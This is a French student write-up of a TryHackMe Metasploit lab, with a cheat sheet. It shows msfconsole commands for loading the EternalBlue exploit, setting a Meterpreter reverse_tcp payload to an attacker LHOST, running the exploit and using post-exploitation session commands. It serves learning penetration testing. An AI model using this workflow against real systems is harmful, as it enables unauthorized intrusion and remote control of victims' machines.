# Metasploit Introduction — TryHackMe - Jules Morice

---

## Introduction  

Dans ce TP, j’ai travaillé sur la room **Metasploit Introduction** de TryHackMe.  
Le but était de comprendre comment fonctionne **Metasploit**, un framework super puissant pour réaliser des tests d’intrusion.  
En tant qu’étudiant, c’était surtout l’occasion de manipuler un vrai outil utilisé par les pros du pentest. 

---

## Présentation du framework Metasploit  

Metasploit est un framework qui permet :  
- de rechercher des vulnérabilités,  
- d’utiliser des exploits prêts à l’emploi,  
- de générer des payloads,  
- de gérer des sessions (Meterpreter par exemple).  

Honnêtement, au début ça fait un peu peur tellement il y a d’options… mais une fois qu’on comprend la logique, ça devient vraiment fun.

---

## cheat sheet

## 🔹 Qu’est-ce que Metasploit ?
Framework de **pentest** permettant de :
- Scanner
- Exploiter des vulnérabilités
- Obtenir un accès (shell / meterpreter)
- Post-exploitation

---

## 🔹 Lancer Metasploit
```bash
msfconsole
```
```bash
msfconsole -q   # mode silencieux
```

---

## 🔹 Structure de Metasploit

| Type | Description |
|----|----|
| exploit | Code pour exploiter une vulnérabilité |
| payload | Code exécuté après exploitation |
| auxiliary | Scan, bruteforce, enumeration |
| post | Post-exploitation |
| encoder | Encodage de payload |
| nop | Instructions NOP |

---

## 🔹 Commandes de base

```bash
help
?
exit
clear
```

---

## 🔹 Rechercher un module
```bash
search <mot-clé>
```
Exemples :
```bash
search smb
search eternalblue
search type:exploit name:windows
```

---

## 🔹 Utiliser un module
```bash
use exploit/windows/smb/ms17_010_eternalblue
```

---

## 🔹 Afficher les options
```bash
show options
show payloads
show targets
show advanced
```

---

## 🔹 Configurer les options
```bash
set RHOSTS 10.10.10.10
set RPORT 445
set LHOST 10.9.0.1
set LPORT 4444
set PAYLOAD windows/x64/meterpreter/reverse_tcp
```

---

## 🔹 Vérifier la vulnérabilité
```bash
check
```

---

## 🔹 Lancer l’exploitation
```bash
run
exploit
exploit -j
```

---

## 🔹 Sessions
```bash
sessions
sessions -i <id>
```

---

## 🔹 Meterpreter – Commandes essentielles

```bash
sysinfo
getuid
pwd
ls
cd
ipconfig
ps
migrate <PID>
shell
background
```

---

## 🔹 Modules auxiliaires (scan)
```bash
use auxiliary/scanner/portscan/tcp
use auxiliary/scanner/smb/smb_version
run
```

---

## 🔹 Bonnes pratiques
- Toujours scanner avec Nmap avant
- Vérifier RHOSTS / LHOST
- Lire `info` avant exploitation
- Tester `check` si disponible

```bash
info
```

---

## 🔹 Résumé rapide
```text
msfconsole
search → use → show options
set RHOSTS / LHOST / PAYLOAD
check
exploit
sessions -i
```


---

## Recherche de modules  

Dans le TP, j’ai appris à utiliser la commande :  
```
search <mot-clé>
```  
Par exemple :  
```
search apache
```  
Ce qui permet de trouver un exploit précis parmi des milliers de modules.

![alt text](image-48.png)

![alt text](image-6.png)

---

## Chargement d’un module  

Une fois le bon exploit trouvé, je l’ai chargé avec :  
```
use <chemin_du_module>
```  

Ensuite, j’ai utilisé :  
```
show options
```  
pour afficher les paramètres obligatoires (comme RHOSTS, RPORT, etc.).

## Msfconsole

### Qui a fourni le module auxiliaire/scanner/ssh/ssh_login ?

```
info auxiliary/scanner/ssh/ssh_login module
```
![alt text](image-8.png)

C'erst "todb"

---

## Configuration de l’exploit  

Comme dans la room SQLMap, il fallait bien configurer la cible.  
Par exemple :  
```
set RHOSTS 10.10.xx.xx
set RPORT 21
```  

Puis, j’ai configuré le payload approprié :  
```
set payload cmd/unix/interact
```  

*Anecdote* : j’avais oublié de mettre le bon payload la première fois, évidemment ça n’a pas marché… classique.

![alt text](image-7.png)

- RPORT (port éloigné): le port sur le système cible l'application vulnérable est en cours d'exécution.

- PAYLOAD : La charge utile que vous allez utiliser avec l'exploit.
    
- LHOST (hôte local): la machine d'attaque (votre boîte d'attaque ou kali Linux) adresse IP.

- LPORT (port local): le port que vous utiliserez pour le shell inversé pour vous connecter. Il s'agit d'un port sur votre machine d'attaque, et vous pouvez le définir sur n'importe quel port non utilisé par une autre application.

- SESSION: Chaque connexion établie au système cible à l'aide de Metasploit aura un ID de session. Vous l'utiliserez avec des modules post-exploitation qui se connecteront au système cible en utilisant une connexion existante.

---

## Lancement de l’attaque  

Quand tout était prêt :  
```
run
```  
ou  
```
exploit
```  

Et là… Metasploit m’a donné une session !  
C’était assez impressionnant de voir à quel point l’outil automatise tout.

---

## Post‑exploitation  

Une fois la session ouverte, j’ai pu exécuter différentes commandes, par exemple :  
```
shell
whoami
uname -a
```

À ce moment-là du TP, j’ai vraiment commencé à comprendre pourquoi Metasploit est autant utilisé dans le monde pro.

---

## Conclusion du TP

Ce TP m’a permis de :  
- comprendre la structure d’un exploit Metasploit,  
- manipuler des modules réels,  
- automatiser une attaque complète,  
- et surtout prendre confiance avec un framework pro.  

C’est clairement un outil que je réutiliserai dans d’autres rooms TryHackMe.  
Même si ça semble complexe au début, la logique devient rapidement naturelle.

